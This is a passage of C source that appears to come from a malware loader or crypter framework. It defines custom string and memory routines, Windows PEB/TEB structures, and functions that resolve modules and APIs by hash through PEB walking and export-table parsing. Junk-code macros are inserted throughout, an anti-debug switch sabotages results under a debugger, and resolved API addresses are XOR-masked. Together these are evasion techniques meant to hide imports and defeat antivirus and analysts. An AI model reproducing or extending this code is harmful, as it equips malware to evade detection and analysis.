        RRandNops(R_RANDOM8, __COUNTER__);
        if (j < output_len) d_buf[j++] = (triple >> 2 * 8) & 0xFF;
        if (j < output_len) d_buf[j++] = (triple >> 1 * 8) & 0xFF;
        if (j < output_len) d_buf[j++] = (triple >> 0 * 8) & 0xFF;
    }
    RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)src_string, (DWORD)dst_buf, (DWORD)GlobhProv);

    return output_len;
}

static uint32_t CALL_TYPE3 RCalcHash(const uint8_t* ptr, int c_ptr) {
	register uint32_t hash = 0;
	register unsigned t;
	for (const uint8_t* m = ptr + c_ptr; ptr < m; ptr++) {
		hash = (hash << 4) + *ptr;
		if ((t = hash & 0xf0000000) != 0)
			hash = ((hash ^ (t >> 24)) & (0x0fffffff));
	}
	return hash;
}

static uint32_t CALL_TYPE1 RCalcHashStringLowerCase(const char* str) {
	register uint32_t Hash = 0;
	register char t;
	RRandNops(R_RANDOM3, __COUNTER__);
	for (char* ch = str; (t = *ch) != '\0'; ch++) {
		if (t >= 'A' && t <= 'Z')
			t += ('a' - 'A');
		Hash = 31u * Hash + ((uint32_t)((uint8_t)t));
	}
	RRandNops(R_RANDOM4, __COUNTER__);
	return Hash;
}

static uint32_t CALL_TYPE2 RCalcHashStringLowerCaseW(const wchar_t* ptr) {
	register uint32_t Hash = 0;
	wchar_t Buf[2];
	RRandNops(R_RANDOM3, __COUNTER__);
	Buf[1] = L'\0';
	for (wchar_t* ch = ptr; *ch != L'\0'; ch++) {
		Buf[0] = *ch;
		API(CharLowerW)(Buf);
		Hash = 31u * Hash + ((uint32_t)((uint8_t)((char*)Buf)[0]));
		Hash = 31u * Hash + ((uint32_t)((uint8_t)((char*)Buf)[1]));
	}
	RRandNops(R_RANDOM4, __COUNTER__);
	return Hash;
}

////////////////////////////////Utils//////////////////////////


static void* CALL_TYPE1 Rmemset(void* _Dst, int Val, size_t _Size) {
	unsigned char v = Val;
	//RRandNops(R_RANDOM1, __COUNTER__);

	//https://learn.microsoft.com/en-us/cpp/intrinsics/stosb?view=msvc-170
	__stosb((unsigned char*) _Dst, v, _Size);

	//for (register char* d = _Dst, *m = d + _Size; d < m; d++)
	//	*d = v;
	
	return _Dst;
}


static void* CALL_TYPE2 Rmemcpy(void* _Dst, void const* _Src, size_t _Size) {
	//RRandNops(R_RANDOM3, __COUNTER__);
	__movsb((unsigned char*) _Dst, (unsigned const char*)_Src, _Size);

	//for (register char* d = _Dst, *s = _Src, *m = s + _Size; s < m; s++, d++)
	//	*d = *s;
	//RRandNops(R_RANDOM2, __COUNTER__);
	return _Dst;
}

static wchar_t* CALL_TYPE3 Rwcscat(wchar_t* Dest, wchar_t const* Source) {
	size_t l = Rwcslen(Dest);
	register wchar_t* c = &(Dest[l]);
	register const wchar_t* s = Source;
	RRandNops(R_RANDOM3, __COUNTER__);
	while ((*c++ = *s++) != L'\0');
	return Dest;
}

static char* CALL_TYPE1 Rstrcat(char* Dest, char const* Source) {
	size_t l = Rstrlen(Dest);
	register char* c = &(Dest[l]);
	register const char* s = Source;
	RRandNops(R_RANDOM3, __COUNTER__);
	while ((*c++ = *s++) != '\0');
	return Dest;
}

static char* CALL_TYPE2 Rstrcatchr(char* _String, char Chr) {
	RRandNops(R_RANDOM6, __COUNTER__);
	size_t l = Rstrlen(_String);
	_String[l] = Chr;
	_String[l + 1] = '\0';
	return _String;
}

static int CALL_TYPE3 Rwcscmp(const wchar_t* str1, const wchar_t* str2) {
	register const wchar_t* a = str1;
	register const wchar_t* b = str2;
	while (L'\0' != *a && *a == *b) {
		a++;
		b++;
	}
	RRandNops(R_RANDOM4, __COUNTER__);
	return (uint16_t)(*a) - (uint16_t)(*b);
}

static wchar_t* CALL_TYPE1 Rwcscpy(wchar_t* Dest, wchar_t const* Source) {
	register wchar_t* c = Dest;
	register const wchar_t* s = Source;
	RRandNops(R_RANDOM5, __COUNTER__);
	while ((*c++ = *s++) != L'\0');
	return Dest;
}

static size_t CALL_TYPE2 Rwcslen(wchar_t const* _String) {
	register wchar_t const* c = _String;
	RRandNops(R_RANDOM6, __COUNTER__);
	for (; *c != L'\0'; c++);
	return c - _String;
}

static wchar_t* CALL_TYPE2 Rwcscatchr(wchar_t* _String, wchar_t Chr) {
	RRandNops(R_RANDOM6, __COUNTER__);
	size_t l = Rwcslen(_String);
	_String[l] = Chr;
	_String[l+1] = L'\0';
	return _String;
}

static size_t CALL_TYPE3 Rstrlen(char const* _Str) {
	register char const* c = _Str;
	RRandNops(R_RANDOM7, __COUNTER__);
	for (; *c != '\0'; c++);
	return c - _Str;
}

static int CALL_TYPE1 Rstrcmp(const char* str1, const char* str2) {
	register const char* a = str1;
	register const char* b = str2;
	RRandNops(R_RANDOM8, __COUNTER__);
	while ('\0' != *a && *a == *b) {
		a++;
		b++;
	}
	RRandNops(R_RANDOM9, __COUNTER__);
	return (uint8_t)(*a) - (uint8_t)(*b);
}

static wchar_t CALL_TYPE2 Rwcslower(wchar_t r) {
	wchar_t Buf[2];
	RRandNops(R_RANDOM1, __COUNTER__);
	Buf[0] = r;
	Buf[1] = L'\0';
	RRandNops(R_RANDOM10, __COUNTER__);
	API(CharLowerW)(Buf);
	return Buf[0];
}


static int CALL_TYPE3 Rwcsicmp(wchar_t const* str1, wchar_t const* str2) {
	RRandNops(R_RANDOM3, __COUNTER__);
	while (L'\0' != *str1 && Rwcslower(*str1) == Rwcslower(*str2)) {
		str1++;
		str2++;
	}
	RRandNops(R_RANDOM2, __COUNTER__);
	return (uint16_t)(Rwcslower(*str1)) - (uint16_t)(Rwcslower(*str2));
}

static char* CALL_TYPE1 Rstrcpy(char* _Dest, char const* _Source) {
	register char* c = _Dest;
	register char const* s = _Source;
	RRandNops(R_RANDOM3, __COUNTER__);
	while ((*c++ = *s++) != '\0');
	return _Dest;
}


R_NAKED_FUNCTION void _chkstk() {
	__asm {
		push	ecx
		lea		ecx, [esp + 4]
		sub		ecx, eax
		sbb		eax, eax
		not		eax
		and		ecx, eax
		mov		eax, esp
		and		eax, 0xFFFFF000
loc_4056E4:
		cmp		ecx, eax
		bnd		jb short loc_4056F4
		mov     eax, ecx
		pop     ecx
		xchg    eax, esp
		mov     eax, [eax]
		mov		[esp + 0], eax
		bnd		retn
loc_4056F4:
		sub     eax, 0x1000
		test	[eax], eax
		jmp     short loc_4056E4
	}
}

////////////////////////////////End Utils//////////////////////////

typedef struct _UNICODE_STRING {
	USHORT Length;
	USHORT MaximumLength;
	PWSTR  Buffer;
} UNICODE_STRING;

typedef UNICODE_STRING *PUNICODE_STRING;
typedef const UNICODE_STRING *PCUNICODE_STRING;

typedef struct _PEB_LDR_DATA {
	BYTE Reserved1[8];
	PVOID Reserved2[3];
	LIST_ENTRY InMemoryOrderModuleList;
} PEB_LDR_DATA, *PPEB_LDR_DATA;

typedef struct _LDR_DATA_TABLE_ENTRY {
	PVOID Reserved1[2];
	LIST_ENTRY InMemoryOrderLinks;
	PVOID Reserved2[2];
	PVOID DllBase;
	PVOID Reserved3[2];
	UNICODE_STRING FullDllName;
	BYTE Reserved4[8];
	PVOID Reserved5[3];
#pragma warning(push)
#pragma warning(disable: 4201) // we'll always use the Microsoft compiler
	union {
		ULONG CheckSum;
		PVOID Reserved6;
	} DUMMYUNIONNAME;
#pragma warning(pop)
	ULONG TimeDateStamp;
} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

typedef struct _RTL_USER_PROCESS_PARAMETERS {
	BYTE Reserved1[16];
	PVOID Reserved2[10];
	UNICODE_STRING ImagePathName;
	UNICODE_STRING CommandLine;
} RTL_USER_PROCESS_PARAMETERS, *PRTL_USER_PROCESS_PARAMETERS;

typedef VOID (NTAPI *PPS_POST_PROCESS_INIT_ROUTINE) (VOID);

typedef struct _PEB {
	BYTE Reserved1[2];
	BYTE BeingDebugged;
	BYTE Reserved2[1];
	PVOID Reserved3[2];
	PPEB_LDR_DATA Ldr;
	PRTL_USER_PROCESS_PARAMETERS ProcessParameters;
	PVOID Reserved4[3];
	PVOID AtlThunkSListPtr;
	PVOID Reserved5;
	ULONG Reserved6;
	PVOID Reserved7;
	ULONG Reserved8;
	ULONG AtlThunkSListPtr32;
	PVOID Reserved9[45];
	BYTE Reserved10[96];
	PPS_POST_PROCESS_INIT_ROUTINE PostProcessInitRoutine;
	BYTE Reserved11[128];
	PVOID Reserved12[1];
	ULONG SessionId;
} PEB, *PPEB;

typedef struct _TEB {
	PVOID Reserved1[12];
	PPEB ProcessEnvironmentBlock;
	PVOID Reserved2[399];
	BYTE Reserved3[1952];
	PVOID TlsSlots[64];
	BYTE Reserved4[8];
	PVOID Reserved5[26];
	PVOID ReservedForOle;  // Windows 2000 only
	PVOID Reserved6[4];
	PVOID TlsExpansionSlots;
} TEB, *PTEB;



static HMODULE CALL_TYPE1 __GetModuleHandle(uint32_t HashName) {
#if defined(_WIN64)
	PTEB pTeb = ((PTEB)(__readgsqword(offsetof(NT_TIB, Self))));
#else
	PTEB pTeb = (PTEB)__readfsdword(0x18);
#endif
	PPEB pPEB = pTeb->ProcessEnvironmentBlock;
	RRandNops(R_RANDOM1, __COUNTER__);
	//RRandApiCall(R_RANDOM2, __COUNTER__, HashName, 0, 234552);
	PLIST_ENTRY moduleListTail = &pPEB->Ldr->InMemoryOrderModuleList;
	PLIST_ENTRY moduleList = moduleListTail->Flink;
	HashName -= ((uint32_t)R_FUNCTION_HASH_ADD);
	do {
		PLDR_DATA_TABLE_ENTRY entry = (PLDR_DATA_TABLE_ENTRY)((unsigned char*)moduleList - (sizeof(LIST_ENTRY)));
		PUNICODE_STRING pDataEntryName = ((PUNICODE_STRING)entry->Reserved4);
		uint32_t HashCurrentName = 0;
		char ch;
		RRandNops(R_RANDOM3, __COUNTER__);
		for (wchar_t* u = pDataEntryName->Buffer; (((char)(ch = *u)) != '.') && (ch != '\0'); u++) {
			if (ch >= 'A' && ch <= 'Z')
				ch += ('a' - 'A');
			HashCurrentName = 31u * HashCurrentName + ((uint32_t)((uint8_t)ch));
		}
		RRandNops(R_RANDOM4, __COUNTER__);
		if (HashCurrentName == HashName) {
#if defined(_WIN64)
			return (HMODULE)((uint64_t)entry->DllBase +
# ifndef R_ENABLE_ANTIDEBUG
				0ull
# else
				((uint64_t)pPEB->BeingDebugged * 342ull)
# endif
				);
#else
			return (HMODULE)((uint32_t)entry->DllBase +
# ifndef R_ENABLE_ANTIDEBUG
				0ul
# else
				((uint32_t)pPEB->BeingDebugged * 342ul)
# endif
				);
#endif
		}
		moduleList = moduleList->Flink;
		RRandNops(R_RANDOM5, __COUNTER__);
	} while (moduleList != moduleListTail);
	//RRandApiCall(R_RANDOM3, __COUNTER__, HashName, 0, 565742);
	return NULL;
}

static void* CALL_TYPE2 __GetProcAddress(HMODULE module, uint32_t HashFunction) {
	char* address = (char*)module;
	char* headerAddress = address + ((PIMAGE_DOS_HEADER)address)->e_lfanew;


	RRandNops(R_RANDOM1, __COUNTER__);
	//RRandApiCall(R_RANDOM2, __COUNTER__, HashFunction, module, 2344335);

	HashFunction -= ((uint32_t)R_FUNCTION_HASH_ADD);
#if defined(_WIN64)
	PIMAGE_DATA_DIRECTORY imageDataDirectory = ((PIMAGE_NT_HEADERS64)headerAddress)->OptionalHeader.DataDirectory;
#else
	PIMAGE_DATA_DIRECTORY imageDataDirectory = ((PIMAGE_NT_HEADERS32)headerAddress)->OptionalHeader.DataDirectory;
#endif
	PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)(address + imageDataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
	uint32_t* names = (char*)address + exports->AddressOfNames;
	for (DWORD i = 0; i < exports->NumberOfFunctions; i++) {
		RRandNops(R_RANDOM2, __COUNTER__);
		uint32_t HashCurrentName = 0;
		for (char* c = (char*)((char*)address + names[i]); *c != '\0'; c++)
			HashCurrentName = 31u * HashCurrentName + ((uint32_t)((uint8_t)*c));
		if (HashCurrentName == HashFunction) {
			RRandNops(R_RANDOM3, __COUNTER__);
			uint16_t NameOrdinal = ((uint16_t*)(address + exports->AddressOfNameOrdinals))[i];
			uint32_t addr = ((uint32_t*)(address + exports->AddressOfFunctions))[NameOrdinal];
			void* procAddr = (void*)(address + addr);
			if (
				(addr > imageDataDirectory[0].VirtualAddress) &&
				(addr < (imageDataDirectory[0].VirtualAddress + imageDataDirectory[0].Size))
			) {
				uint32_t ModuleId = 0;
				char* cc = procAddr;
				for (; *cc != '.'; cc++) {
					char ch = *cc;
					if (ch >= 'A' && ch <= 'Z')
						ch += ('a' - 'A');
					ModuleId = 31u * ModuleId + ((uint32_t)((uint8_t)ch));
				}
				cc++;
				uint32_t Hash = 0;
				for (char* c = cc; *c != '\0'; c++)
					Hash = 31u * Hash + ((uint32_t)((uint8_t)*c));
				return __GetProcAddress(__GetModuleHandle(ModuleId + ((uint32_t)R_FUNCTION_HASH_ADD)), Hash + ((uint32_t)R_FUNCTION_HASH_ADD));
			} else {
				return (void*)(((UINT_PTR)procAddr) ^ R_API_HASH);
			}
			RRandNops(R_RANDOM4, __COUNTER__);
		}
	}
	//RRandApiCall(R_RANDOM3, __COUNTER__, HashFunction, module, 4238789);
	return NULL;
}


///////////////////////////////////////////////////////
